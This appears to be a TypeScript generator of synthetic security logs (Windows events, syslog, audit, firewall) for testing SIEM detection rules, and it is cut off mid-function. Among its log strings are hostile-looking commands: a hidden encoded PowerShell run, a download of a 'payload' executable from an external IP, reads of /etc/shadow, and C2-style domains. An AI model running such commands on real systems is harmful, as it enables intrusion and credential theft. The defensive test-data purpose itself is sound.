import { STANZAS } from "../constants/stanzas";

export interface HecEvent {
  index: string; sourcetype: string; host: string; source: string; event: string;
}

// ── Helpers ───────────────────────────────────────────────────────────────────
const pick = <T>(arr: T[]): T => arr[Math.floor(Math.random() * arr.length)];
const rand = (min: number, max: number) => Math.floor(Math.random() * (max - min + 1)) + min;
const hex  = (n: number) => [...Array(n)].map(() => rand(0,15).toString(16)).join("");
const ts   = () => new Date().toISOString().replace("T"," ").replace("Z","");
const ms   = () => new Date().toISOString();
const auditTs = () => (Date.now() / 1000).toFixed(3);
// "+0800" for UTC+8; getTimezoneOffset() has the opposite sign
const tzOffset = () => {
  const min = -new Date().getTimezoneOffset();
  const abs = Math.abs(min);
  return `${min < 0 ? "-" : "+"}${String(Math.floor(abs / 60)).padStart(2, "0")}${String(abs % 60).padStart(2, "0")}`;
};

// Attacks that the detection rules look for. They come at a fixed interval, so that
// they turn up at any rate and do not flood the rules at a high one.
const ATTACK_INTERVAL_MS = 5 * 60_000;
let nextPrivilegedPodAt = 0;
let nextMfaAttackAt = 0;
let mfaVictim: { user: string; loginAt: number } | null = null;

const iip = () => pick([
  () => `10.${rand(0,10)}.${rand(0,255)}.${rand(1,254)}`,
  () => `10.${rand(10,50)}.${rand(1,5)}.${rand(1,254)}`,
  () => `172.${rand(16,31)}.${rand(1,5)}.${rand(1,254)}`,
  () => `192.168.${rand(1,10)}.${rand(1,254)}`,
])();
const eip = () => `${pick([23,34,45,52,54,66,72,80,85,94,103,104,128,140,162,167,180,182,185,191,193,195,198,203,204,209,212,216,218])}.${rand(0,255)}.${rand(0,255)}.${rand(1,254)}`;
const ip  = () => Math.random() < 0.45 ? iip() : eip();
const port = () => rand(1024,65535);
const sid  = () => `S-1-5-21-${rand(1000000000,3999999999)}-${rand(1000000000,3999999999)}-${rand(1000000000,3999999999)}-${rand(1000,9999)}`;

const USERS = ["alice","bob","carol","dave","eve","frank","grace","henry","ivan","julia",
  "kumar","lena","mike","nina","oscar","paula","raj","sara","tom","wendy",
  "xiao","zhang","j.smith","m.jones","svc_app","svc_db","svc_backup","deploy","ansible","jenkins"];
const user = () => pick(USERS);

const LINUX_HOSTS = ["web-prod-01","web-prod-02","api-server-01","api-server-02",
  "db-primary-01","db-replica-01","cache-01","k8s-worker-01","k8s-worker-02",
  "bastion-01","vpn-gw-01","proxy-01","lb-ext-01","mail-01","monitor-01"];
const WIN_HOSTS = ["WIN-DC01","WIN-DC02","WIN-FILE-01","WIN-SRV-APP01","WIN-SRV-APP02",
  "LAPTOP-HR-001","LAPTOP-DEV-023","LAPTOP-FIN-007","WORKSTATION-OPS-01","WIN-JUMP-01"];
const host = () => pick([...LINUX_HOSTS, ...WIN_HOSTS]);

const UAS = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.130 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
  "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
  "python-requests/2.31.0", "curl/8.4.0", "Go-http-client/2.0",
  "aws-sdk-go/1.50.0 (go1.21.5; linux; amd64)", "Googlebot/2.1 (+http://www.google.com/bot.html)",
];
const ua = () => pick(UAS);

const URIS = ["/","/api/v1/health","/api/v1/users","/api/v1/users/profile","/api/v1/users/list",
  "/api/v2/orders","/api/v2/products","/api/v1/auth/login","/api/v1/auth/logout","/api/v1/auth/refresh",
  "/api/v2/reports/export","/api/v2/analytics","/api/v1/notifications","/api/v1/search",
  "/admin/","/admin/users","/admin/settings","/admin/logs",
  "/static/js/main.chunk.js","/static/css/main.css","/favicon.ico","/robots.txt",
  "/metrics","/actuator/health","/actuator/env","/swagger-ui.html",
  "/wp-admin/","/wp-login.php","/.env","/.git/config","/config.php","/api/v1/upload"];
const uri = () => pick(URIS);

const DOMAINS = ["google.com","github.com","microsoft.com","cloudflare.com","amazonaws.com",
  "fastly.net","akamaiedge.net","s3.amazonaws.com","update.googleapis.com",
  "ocsp.digicert.com","crl.microsoft.com","windowsupdate.com","office365.com",
  "corp.local","internal.company.com","ad.company.com","sso.company.com",
  "update-cdn.xyz","metrics-beacon.net","cdn-static.ru","telemetry-svc.io",
  "malware-c2.net","beacon.evil.com"];
const domain = () => pick(DOMAINS);

const WIN_PROCS = [
  "C:\\Windows\\System32\\lsass.exe","C:\\Windows\\System32\\svchost.exe",
  "C:\\Windows\\System32\\services.exe","C:\\Windows\\System32\\winlogon.exe",
  "C:\\Windows\\explorer.exe","C:\\Windows\\System32\\cmd.exe",
  "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
  "C:\\Windows\\System32\\wscript.exe","C:\\Windows\\System32\\mshta.exe",
  "C:\\Windows\\SysWOW64\\regsvr32.exe","C:\\Windows\\System32\\rundll32.exe",
  "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
  "C:\\Users\\Public\\Downloads\\setup.exe","C:\\Windows\\Temp\\svchost32.exe",
];

const AWS_REGIONS = ["us-east-1","us-east-2","us-west-1","us-west-2","eu-west-1","eu-central-1","ap-southeast-1","ap-northeast-1"];
const AWS_ACCT = () => `${rand(100000000000,999999999999)}`;
const _arn = (svc: string, res: string) => `arn:aws:${svc}:${pick(AWS_REGIONS)}:${AWS_ACCT()}:${res}`; void _arn;

const MITRE = ["T1059.001","T1055","T1078","T1003","T1021.002","T1053.005","T1136","T1547.001","T1204","T1566.001","T1190","T1110"];

/** An MFA factor is deactivated, then the same user signs in half a minute later. */
function nextMfaAttackStep(): { eventType: string; user: string } | null {
  const now = Date.now();
  if (mfaVictim) {
    if (now < mfaVictim.loginAt) return null;
    const step = { eventType: "user.session.start", user: mfaVictim.user };
    mfaVictim = null;
    return step;
  }
  if (now < nextMfaAttackAt) return null;
  nextMfaAttackAt = now + ATTACK_INTERVAL_MS;
  mfaVictim = { user: user(), loginAt: now + 30_000 };
  return { eventType: "user.mfa.factor.deactivate", user: mfaVictim.user };
}

function isPrivilegedPodDue(): boolean {
  if (Date.now() < nextPrivilegedPodAt) return false;
  nextPrivilegedPodAt = Date.now() + ATTACK_INTERVAL_MS;
  return true;
}

// ── Generators ────────────────────────────────────────────────────────────────
const generators: Record<string, () => string> = {

  // ── Windows ──────────────────────────────────────────────────────────────────
  "WinEventLog:Security": () => {
    const eid = pick([4624,4624,4625,4625,4648,4672,4688,4698,4720,4740,4768,4769,4776]);
    const computer = pick(WIN_HOSTS); const u = user(); const t = ts();
    if (eid === 4624) {
      const ltype = pick([2,3,3,3,7,10,11]);
      const lnames: Record<number,string> = {2:"Interactive",3:"Network",7:"Unlock",10:"RemoteInteractive",11:"CachedInteractive"};
      return `${t} EventCode=4624 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=S-1-5-18 SubjectUserName=SYSTEM SubjectDomainName=NT_AUTHORITY SubjectLogonId=0x3e7 TargetUserSid=${sid()} TargetUserName=${u} TargetDomainName=CORP TargetLogonId=0x${hex(6)} LogonType=${ltype} LogonTypeName=${lnames[ltype]||"Network"} AuthenticationPackageName=${pick(["Kerberos","NTLM","Negotiate"])} WorkstationName=${pick(WIN_HOSTS)} IpAddress=${ip()} IpPort=${port()} ProcessName=${pick(WIN_PROCS)}`;
    }
    if (eid === 4625) {
      const sub = pick(["0xC000006D","0xC000006A","0xC0000064","0xC000006F","0xC000015B"]);
      const msgs: Record<string,string> = {"0xC000006D":"Unknown user name or bad password","0xC000006A":"Wrong password","0xC0000064":"User name does not exist","0xC000006F":"Account logon time restriction","0xC000015B":"Logon type not granted"};
      return `${t} EventCode=4625 ComputerName=${computer} Keywords=Audit_Failure SubjectUserSid=S-1-0-0 TargetUserName=${u} TargetDomainName=${pick(["CORP","WORKGROUP",""])} FailureReason=${msgs[sub]||"Unknown"} Status=0xC000006D SubStatus=${sub} LogonType=${pick([3,8,10])} LogonTypeName=Network IpAddress=${eip()} IpPort=${port()} WorkstationName=${pick(WIN_HOSTS)}`;
    }
    if (eid === 4688) {
      const proc = pick(WIN_PROCS); const parent = pick(WIN_PROCS);
      const cmdlines: Record<string,string> = {
        "C:\\Windows\\System32\\cmd.exe": pick([`cmd.exe /c whoami`,`cmd.exe /c net user /domain`,`cmd.exe /c ipconfig /all`,`cmd.exe /c dir C:\\Users`]),
        "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe": pick([`powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc ${hex(64)}`,`powershell.exe Get-ADUser -Filter *`,`powershell.exe Invoke-WebRequest -Uri http://${eip()}/payload -OutFile C:\\Temp\\p.exe`]),
      };
      const cmd = cmdlines[proc] || `${proc.split("\\").pop()} -s -k netsvcs`;
      return `${t} EventCode=4688 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=${sid()} SubjectUserName=${u} SubjectDomainName=CORP SubjectLogonId=0x${hex(6)} NewProcessId=0x${hex(4)} NewProcessName=${proc} TokenElevationType=TokenElevationTypeLimited ProcessId=0x${hex(4)} CommandLine=${cmd} ParentProcessName=${parent}`;
    }
    if (eid === 4698) {
      return `${t} EventCode=4698 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=${sid()} SubjectUserName=${u} SubjectDomainName=CORP TaskName=\\Microsoft\\Windows\\${pick(["WindowsUpdate","Defrag","DiskCleanup","SyncCenter","NetTrace","UpdateOrchestrator"])}\\${pick(["Scheduled","Automatic","SystemTask"])}_${rand(1000,9999)} TaskContent=<Task xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><TimeTrigger><StartBoundary>${ts()}</StartBoundary></TimeTrigger></Triggers><Actions><Exec><Command>${pick(WIN_PROCS)}</Command><Arguments>/c ${hex(8)}.bat</Arguments></Exec></Actions></Task>`;
    }
    if (eid === 4720) return `${t} EventCode=4720 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=${sid()} SubjectUserName=${u} SubjectDomainName=CORP SubjectLogonId=0x${hex(6)} TargetUserName=svc_${hex(4)} TargetDomainName=CORP TargetSid=${sid()} SamAccountName=svc_${hex(4)} DisplayName=Service_Account_${rand(100,999)} UserPrincipalName=svc_${hex(4)}@corp.local AccountExpires=%%Never PasswordLastSet=${ts()} PrimaryGroupId=513`;
    if (eid === 4740) return `${t} EventCode=4740 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=S-1-5-18 SubjectUserName=SYSTEM SubjectDomainName=NT_AUTHORITY TargetUserName=${u} TargetDomainName=CORP CallerComputerName=${pick(WIN_HOSTS)}`;
    if (eid === 4768) return `${t} EventCode=4768 ComputerName=${computer} Keywords=Audit_Success TargetUserName=${u} TargetDomainName=CORP TargetSid=${sid()} ServiceName=krbtgt ServiceSid=S-1-5-21-${rand(1000000000,3999999999)}-502 TicketOptions=0x40810010 Status=0x0 TicketEncryptionType=0x12 PreAuthType=2 IpAddress=::ffff:${iip()} IpPort=${port()} CertIssuerName= CertSerialNumber= CertThumbprint=`;
    if (eid === 4776) return `${t} EventCode=4776 ComputerName=${computer} Keywords=${pick(["Audit_Success","Audit_Failure","Audit_Failure"])} AuthenticationPackage=MICROSOFT_AUTHENTICATION_PACKAGE_V1_0 LogonAccount=${u} SourceWorkstation=${pick(WIN_HOSTS)} ErrorCode=${pick(["0x0","0x0","0x0","0xC0000064","0xC000006A","0xC0000234"])}`;
    if (eid === 4648) return `${t} EventCode=4648 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=${sid()} SubjectUserName=${user()} SubjectDomainName=CORP SubjectLogonId=0x${hex(6)} TargetUserName=${u} TargetDomainName=CORP TargetServerName=${pick(WIN_HOSTS)} TargetInfo=${pick(WIN_HOSTS)} ProcessId=0x${hex(4)} ProcessName=${pick(WIN_PROCS)} IpAddress=${iip()} IpPort=${port()}`;
    if (eid === 4769) return `${t} EventCode=4769 ComputerName=${computer} Keywords=Audit_Success TargetUserName=${u}@CORP.LOCAL TargetDomainName=CORP.LOCAL ServiceName=${pick(WIN_HOSTS)}$ ServiceSid=${sid()} TicketOptions=0x40810000 TicketEncryptionType=${pick(["0x12","0x12","0x12","0x17"])} IpAddress=::ffff:${iip()} IpPort=${port()} Status=0x0 TransmittedServices=-`;
    return `${t} EventCode=4672 ComputerName=${computer} Keywords=Audit_Success SubjectUserSid=${sid()} SubjectUserName=${u} SubjectDomainName=CORP SubjectLogonId=0x${hex(6)} PrivilegeList=SeSecurityPrivilege\n\t\t\tSeTakeOwnershipPrivilege\n\t\t\tSeLoadDriverPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeRestorePrivilege\n\t\t\tSeDebugPrivilege`;
  },

  "WinEventLog:System": () => {
    const eid = pick([7036,7036,7040,7045,6005,6006,1074,55,41,10016]);
    const computer = pick(WIN_HOSTS); const t = ts();
    const svcs = ["wuauserv","BITS","Spooler","WinDefend","EventLog","Schedule","SamSs","Netlogon","LanmanServer","W32Time","CryptSvc","DcomLaunch"];
    if (eid === 7036) return `${t} EventCode=7036 ComputerName=${computer} Level=Information Source=Service_Control_Manager ServiceName=${pick(svcs)} ImagePath=C:\\Windows\\system32\\svchost.exe CurrentState=${pick(["running","stopped"])}`;
    if (eid === 7045) return `${t} EventCode=7045 ComputerName=${computer} Level=Information Source=Service_Control_Manager ServiceName=${pick(["svc_"+hex(6),"update_helper","net_monitor","sys_agent"])} ServiceType=user_mode_service StartType=${pick(["auto start","demand start","disabled"])} ImagePath=${pick(["C:\\Windows\\Temp\\"+hex(8)+".exe","C:\\ProgramData\\"+hex(6)+"\\svc.exe","C:\\Windows\\System32\\svchost.exe -k netsvcs"])} ServiceAccount=LocalSystem`;
    if (eid === 41)   return `${t} EventCode=41 ComputerName=${computer} Level=Critical Source=Microsoft-Windows-Kernel-Power BugcheckCode=${rand(0,512)} BugcheckParameter1=0x${hex(16)} BugcheckParameter2=0x${hex(16)} SleepInProgress=false PowerButtonTimestamp=0 BootAppStatus=0`;
    if (eid === 1074) return `${t} EventCode=1074 ComputerName=${computer} Level=Information Source=USER32 ImagePath=C:\\Windows\\system32\\shutdown.exe Reason=No title for this reason could be found ShutdownType=${pick(["restart","shutdown","power off"])} User=${pick(WIN_HOSTS)}\\${user()} Comment=`;
    if (eid === 10016) return `${t} EventCode=10016 ComputerName=${computer} Level=Warning Source=Microsoft-Windows-DistributedCOM AppID={${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}} CLSID={${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}} User=${pick(WIN_HOSTS)}\\${user()} SecurityID=${sid()} AccessType=local activation PermissionType=configuration`;
    return `${t} EventCode=${eid} ComputerName=${computer} Level=${pick(["Information","Warning","Error"])} Source=${pick(["Service_Control_Manager","EventLog","Kernel-Power","Microsoft-Windows-WindowsUpdateClient","disk","volmgr"])} Message=${pick(["The system time has changed","Disk I/O error on device \\Device\\Harddisk0\\DR0","The following boot-start or system-start driver(s) failed to load: cdrom","Windows Update successfully installed the following update: KB"+rand(1000000,9999999)])}`;
  },

  "WinEventLog:Application": () => {
    const eid = pick([1000,1001,1002,1026,11707,11708,2001]);
    const computer = pick(WIN_HOSTS); const t = ts();
    if (eid === 1000) {
      const app = pick(["WINWORD.EXE","EXCEL.EXE","OUTLOOK.EXE","chrome.exe","firefox.exe","python.exe","java.exe"]);
      return `${t} EventCode=1000 ComputerName=${computer} Level=Error Source=Application_Error FaultingApplicationName=${app} FaultingApplicationVersion=${rand(10,120)}.${rand(0,9)}.${rand(1000,9999)}.${rand(0,999)} FaultingApplicationPath=C:\\Program Files\\${app} FaultingModuleName=${pick(["ntdll.dll","kernel32.dll","KERNELBASE.dll","ucrtbase.dll","clr.dll"])} ExceptionCode=0x${pick(["c0000005","c0000374","80000003","c0000409"])} FaultingProcessId=0x${hex(4)} ReportId=${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`;
    }
    if (eid === 1026) return `${t} EventCode=1026 ComputerName=${computer} Level=Error Source=.NET_Runtime Application=${pick(["CompanyApp.exe","DataProcessor.exe","ReportService.exe"])} FrameworkVersion=v4.0.30319 Description=The process was terminated due to an unhandled exception. Exception Info: System.${pick(["NullReferenceException","OutOfMemoryException","StackOverflowException","UnauthorizedAccessException"])} at ${pick(["System.Data.SqlClient.SqlConnection.Open()","System.Net.HttpWebRequest.GetResponse()","CompanyApp.Services.AuthService.ValidateToken()"])}`;
    return `${t} EventCode=${eid} ComputerName=${computer} Level=${pick(["Information","Error","Warning"])} Source=${pick(["MsiInstaller","VSSetup","Application_Error","Windows_Error_Reporting"])} User=${pick(WIN_HOSTS)}\\${user()} Message=${pick(["Product: CompanyApp -- Installation operation completed successfully","Hanging application chrome.exe version "+rand(100,130)+".0.0.0","The Windows Installer service could not be accessed"])}`;
  },

  // ── Linux ─────────────────────────────────────────────────────────────────────
  "syslog": () => {
    const h = pick(LINUX_HOSTS); const t = ts();
    const prog = pick(["systemd","kernel","sshd","cron","sudo","su","CRON","NetworkManager","auditd","rsyslogd","postfix/master","dbus-daemon"]);
    const pid = rand(1000,65534);
    const msgs: Record<string, string[]> = {
      "systemd":        [`Started ${pick(["nginx.service","postgresql.service","docker.service","cron.service","sshd.service"])}.`, `Stopping ${pick(["User Slice of UID "+rand(1000,2000),"Session "+rand(1,999)+" of user "+user()])}.`, `Failed to start ${pick(["network.service","firewalld.service"])}. Result: exit-code.`],
      "kernel":         [`iptables: IN=eth0 OUT= MAC=${[...Array(6)].map(()=>hex(2)).join(":")} SRC=${eip()} DST=${iip()} PROTO=${pick(["TCP","UDP"])} SPT=${port()} DPT=${pick([22,80,443,3306,5432,6379])} ${pick(["DPT=22 WINDOW=1024 RES=0x00 SYN URGP=0","DPT=3306 WINDOW=0 RES=0x00 RST URGP=0"])}`,`Out of memory: Kill process ${rand(1000,9999)} (${pick(["java","python","node","postgres"])}) score ${rand(50,999)} or sacrifice child`,`EXT4-fs error (device sda1): ext4_validate_block_bitmap:376: comm kworker/u4:2: bg ${rand(0,500)}: bad block bitmap checksum`],
      "sshd":           [`Accepted publickey for ${user()} from ${ip()} port ${port()} ssh2: RSA SHA256:${hex(43)}`,`Accepted password for ${user()} from ${iip()} port ${port()} ssh2`,`Failed password for ${pick(["invalid user "+user(),user()])} from ${eip()} port ${port()} ssh2`,`Connection closed by ${ip()} port ${port()} [preauth]`,`pam_unix(sshd:session): session opened for user ${user()} by (uid=0)`,`Received disconnect from ${eip()} port ${port()}: 11: disconnected by user`],
      "sudo":           [`${user()} : TTY=pts/${rand(0,9)} ; PWD=${pick(["/home/"+user(),"/var/log","/opt/app","/etc"])} ; USER=root ; COMMAND=${pick(["/usr/bin/systemctl restart nginx","/usr/bin/tail -f /var/log/syslog","/usr/sbin/visudo","/usr/bin/find / -name '*.conf'","/usr/bin/passwd "+user(),"/usr/bin/apt-get update","/usr/bin/cat /etc/shadow"])}`],
      "CRON":           [`(${user()}) CMD (${pick(["/usr/bin/python3 /opt/scripts/backup.py","/usr/bin/find /tmp -mtime +7 -delete","/usr/bin/certbot renew --quiet","/opt/app/health_check.sh >> /var/log/health.log 2>&1","/usr/bin/rsync -avz /data/ backup-server:/backup/"])})`, `(root) CMD (run-parts /etc/cron.daily)`],
      "NetworkManager": [`<info>  [${ts()}] device (eth0): state change: ip-config -> activated (reason 'none', sys-iface-state: 'managed')`,`<warn>  [${ts()}] ifcfg-rh: (${iip()}) unrecognized connection profile in /etc/sysconfig/network-scripts`],
    };
    const selected = (msgs[prog] || [`Service ${prog} is active`]);
    return `${t} ${h} ${prog}[${pid}]: ${pick(selected)}`;
  },

  "linux_secure": () => {
    const h = pick(LINUX_HOSTS); const t = ts();
    const variant = pick(["accept_pw","accept_key","fail_pw","fail_user","disconnect","pam_open","pam_close","sudo_session","break_in"]);
    const u = user(); const src = ip();
    if (variant === "accept_key")   return `${t} ${h} sshd[${rand(1000,65534)}]: Accepted publickey for ${u} from ${src} port ${port()} ssh2: RSA SHA256:${hex(43)} ED25519 SHA256:${hex(43)}`;
    if (variant === "accept_pw")    return `${t} ${h} sshd[${rand(1000,65534)}]: Accepted password for ${u} from ${iip()} port ${port()} ssh2`;
    if (variant === "fail_pw")      return `${t} ${h} sshd[${rand(1000,65534)}]: Failed password for ${pick(["invalid user "+user(),u])} from ${eip()} port ${port()} ssh2`;
    if (variant === "fail_user")    return `${t} ${h} sshd[${rand(1000,65534)}]: Invalid user ${u} from ${eip()} port ${port()}`;
    if (variant === "disconnect")   return `${t} ${h} sshd[${rand(1000,65534)}]: Disconnected from ${pick(["authenticating","invalid"])} user ${u} ${src} port ${port()} [preauth]`;
    if (variant === "pam_open")     return `${t} ${h} sshd[${rand(1000,65534)}]: pam_unix(sshd:session): session opened for user ${u}(uid=${rand(1000,9999)}) by ${u}(uid=0)`;
    if (variant === "pam_close")    return `${t} ${h} sshd[${rand(1000,65534)}]: pam_unix(sshd:session): session closed for user ${u}`;
    if (variant === "sudo_session") return `${t} ${h} sudo: pam_unix(sudo:session): session opened for user root by ${u}(uid=${rand(1000,9999)})`;
    return `${t} ${h} sshd[${rand(1000,65534)}]: message repeated ${rand(3,50)} times: [ Failed password for ${u} from ${eip()} port ${port()} ssh2]`;
  },

  "linux:audit": () => {
    const type = pick(["SYSCALL","USER_AUTH","USER_LOGIN","USER_CMD","EXECVE","PROCTITLE","ADD_USER","DEL_USER","USER_CHAUTHTOK","AVC","NETFILTER_PKT"]);
    const pid = rand(1000,65534); const uid = rand(0,9999);
    if (type === "SYSCALL")   return `type=SYSCALL msg=audit(${auditTs()}:${rand(1,99999)}): arch=c000003e syscall=${pick([2,3,59,105,106,59,162,281])} success=${pick(["yes","yes","yes","no"])} exit=${rand(-1,0)} a0=0x${hex(6)} a1=0x${hex(6)} a2=0x${hex(4)} a3=0x0 items=2 ppid=${rand(1000,65534)} pid=${pid} auid=${uid} uid=${uid} gid=${uid} euid=${uid} suid=${uid} fsuid=${uid} egid=${uid} sgid=${uid} fsgid=${uid} tty=pts${rand(0,9)} ses=${rand(1,999)} comm="${pick(["bash","sudo","python3","sshd","cron"])}" exe="${pick(["/bin/bash","/usr/bin/sudo","/usr/bin/python3","/usr/sbin/sshd"])}" subj=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023 key=${pick(["null","privileged","access","modify"])}`;
    if (type === "USER_CMD")  return `type=USER_CMD msg=audit(${auditTs()}:${rand(1,99999)}): pid=${pid} uid=${uid} auid=${uid} ses=${rand(1,999)} subj=unconfined_u:unconfined_r:unconfined_t:s0 msg='cwd="${pick(["/root","/home/"+user(),"/var/log"])}" cmd="${pick(["id","whoami","cat /etc/passwd","find / -perm -4000","netstat -antp","ss -tulnp","ps aux","cat /etc/shadow"])}" terminal=pts/${rand(0,9)} res=success'`;
    if (type === "AVC")       return `type=AVC msg=audit(${auditTs()}:${rand(1,99999)}): avc:  denied  { ${pick(["read","write","execute","open","create","unlink"])} } for  pid=${pid} comm="${pick(["nginx","apache2","mysqld","sshd"])}" name="${pick(["passwd","shadow","sudoers","ssl/private"])}" dev="sda1" ino=${rand(100000,999999)} scontext=system_u:system_r:${pick(["httpd_t","sshd_t","mysqld_t"])}:s0 tcontext=system_u:object_r:${pick(["shadow_t","cert_t","passwd_file_t"])}:s0 tclass=${pick(["file","dir","lnk_file"])} permissive=0`;
    return `type=${type} msg=audit(${auditTs()}:${rand(1,99999)}): pid=${pid} uid=${uid} auid=${uid} ses=${rand(1,999)} subj=unconfined_u:unconfined_r:unconfined_t:s0 msg='op=${pick(["PAM:authentication","PAM:session_open","PAM:session_close","changing-password"])} grantors=pam_unix acct="${user()}" exe="${pick(["/usr/sbin/sshd","/usr/bin/login","/usr/bin/sudo"])}" hostname=${ip()} addr=${ip()} terminal=${pick(["ssh","pts/0","pts/1","tty1"])} res=${pick(["success","failed","failed"])}'`;
  },

  // ── Network ───────────────────────────────────────────────────────────────────
  "cisco:asa": () => {
    const msgid = pick([302013,302014,302015,302016,302020,302021,106001,106006,106023,111008,302022,305011,313001,710003]);
    const t = ts(); const h = pick(["fw-ext-01","fw-int-01","fw-dmz-01"]);
    const proto = pick(["TCP","UDP"]);
    if (msgid===302013) return `${t} ${h} %ASA-6-302013: Built ${proto} connection ${rand(100000,9999999)} for ${pick(["outside","dmz","inside"])}:${eip()}/${port()} (${eip()}/${port()}) to ${pick(["inside","dmz"])}:${iip()}/${pick([80,443,8080,8443])} (${iip()}/${pick([80,443,8080])})`;
    if (msgid===302014) return `${t} ${h} %ASA-6-302014: Teardown ${proto} connection ${rand(100000,9999999)} for ${pick(["outside","dmz"])}:${eip()}/${port()} to inside:${iip()}/${pick([80,443,22])} duration 0:${String(rand(0,59)).padStart(2,"0")}:${String(rand(0,59)).padStart(2,"0")} bytes ${rand(500,9999999)} ${pick(["TCP FINs","TCP Reset-I","TCP Reset-O","SYN Timeout"])}`;
    if (msgid===106001) return `${t} ${h} %ASA-2-106001: Inbound TCP connection denied from ${eip()}/${port()} to ${iip()}/${pick([22,3389,445,23,21])} flags ${pick(["SYN","SYN ACK","FIN"])} on interface ${pick(["outside","dmz"])}`;
    if (msgid===106023) return `${t} ${h} %ASA-4-106023: Deny ${proto} src ${pick(["outside","dmz"])}:${eip()}/${port()} dst inside:${iip()}/${pick([22,3389,445,1433,3306])} by access-group "${pick(["ACL_OUTSIDE_IN","ACL_DMZ_IN","block_known_bad"])}" [0x${hex(8)}, 0x${hex(8)}]`;
    if (msgid===111008) return `${t} ${h} %ASA-5-111008: User '${user()}' executed the '${pick(["enable","show run","show conn","show xlate","copy running-config tftp","write memory","reload"])}' command.`;
    if (msgid===710003) return `${t} ${h} %ASA-3-710003: ${proto} access denied by ACL from ${eip()}/${port()} to ${pick(["outside","dmz"])}:${iip()}/${pick([8443,4444,9001,4443])}`;
    return `${t} ${h} %ASA-${rand(1,7)}-${rand(100000,999999)}: ${pick(["Built","Teardown","Deny"])} ${proto} connection for faddr ${eip()}/${port()} gaddr ${iip()}/${port()} laddr ${iip()}/${port()}`;
  },

  "pan:traffic": () => {
    const t = ts(); const s = iip(); const d = Math.random()<0.3?eip():iip();
    const app = pick(["web-browsing","ssl","dns","smtp","ssh","ftp","rdp","mysql","oracle","unknown-tcp","ms-rdp","netbios-ss","quic","ms-onedrive"]);
    const rule = pick(["Allow_Internal","Allow_Web","Allow_VPN_Users","Block_High_Risk","Deny_Unknown","Allow_DNS","Allow_Email"]);
    const bytes_s = rand(200,9999999); const bytes_d = rand(200,9999999);
    return `${t},${rand(1,9999)},TRAFFIC,${pick(["start","end","drop","deny"])},${rand(1,9999)},${rand(1,999)},${s},${d},${pick([iip(),"0.0.0.0"])},${pick([d,"0.0.0.0"])},${rule},${pick(["alice","bob","carol",user()])},${pick(["trust","untrust","dmz"])},${pick(["trust","untrust","dmz"])},${app},${rand(0,65535)},${rand(0,65535)},${pick(["vsys1","vsys2"])},${pick(["PA-VM","PA-3220","PA-5260"])},${bytes_s},${bytes_d},${rand(1,9999)},${rand(1,9999)},${pick(["0x19","0x00","0x13"])},${pick(["6","17","1"])},${rand(1,3600)},${pick(["allow","allow","allow","deny"])},${rand(0,99)},${rand(0,3)},${pick(["from-policy","syn-ack","pbf-nexthop"])},${pick(["","from-policy",""])},${hex(16)}`;
  },

  "fgt_traffic": () => {
    const t = ts(); const devname = pick(["FGT60F","FGT100E","FGT200E","FGT300E"]);
    const action = pick(["accept","accept","accept","deny","drop","close"]);
    const app = pick(["HTTPS","HTTP","DNS","SSH","FTP","RDP","SMB","SMTP","IMAP","MySQL"]);
    return `date=${t.split(" ")[0]} time=${t.split(" ")[1]} devname="${devname}" devid="FG${rand(100,999)}FTKXXXXXX" logid="${String(rand(1,9999)).padStart(10,"0")}" type="traffic" subtype="${pick(["forward","local","multicast"])}" level="${pick(["notice","warning","information"])}" vd="root" eventtime=${Date.now()} srcip=${ip()} srcport=${port()} srcintf="${pick(["port1","port2","internal","wan1"])}" srcintfrole="${pick(["lan","wan","dmz"])}" dstip=${ip()} dstport=${pick([80,443,22,25,53,3389,3306,5432])} dstintf="${pick(["port2","wan1","dmz"])}" dstintfrole="${pick(["lan","wan","dmz"])}" poluuid="${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}" sessionid=${rand(1000000,9999999)} proto=${pick([6,17,1])} action="${action}" policyid=${rand(1,100)} policytype="policy" service="${app}" dstcountry="${pick(["United States","China","Russia","Germany","United Kingdom","Reserved"])}" srccountry="${pick(["Reserved","United States"])}" trandisp="${pick(["snat","noop"])}" duration=${rand(1,3600)} sentbyte=${rand(100,9999999)} rcvdbyte=${rand(100,9999999)} sentpkt=${rand(1,9999)} rcvdpkt=${rand(1,9999)} appcat="${pick(["Web.Client","Network.Service","Email","Remote.Access","Business"])}" app="${app}"`;
  },

  "cp_log": () => {
    const t = ts(); const h = pick(["fw-ext-01","fw-int-01","gw-corp-01"]);
    const action = pick(["Accept","Accept","Accept","Drop","Reject","Encrypt"]);
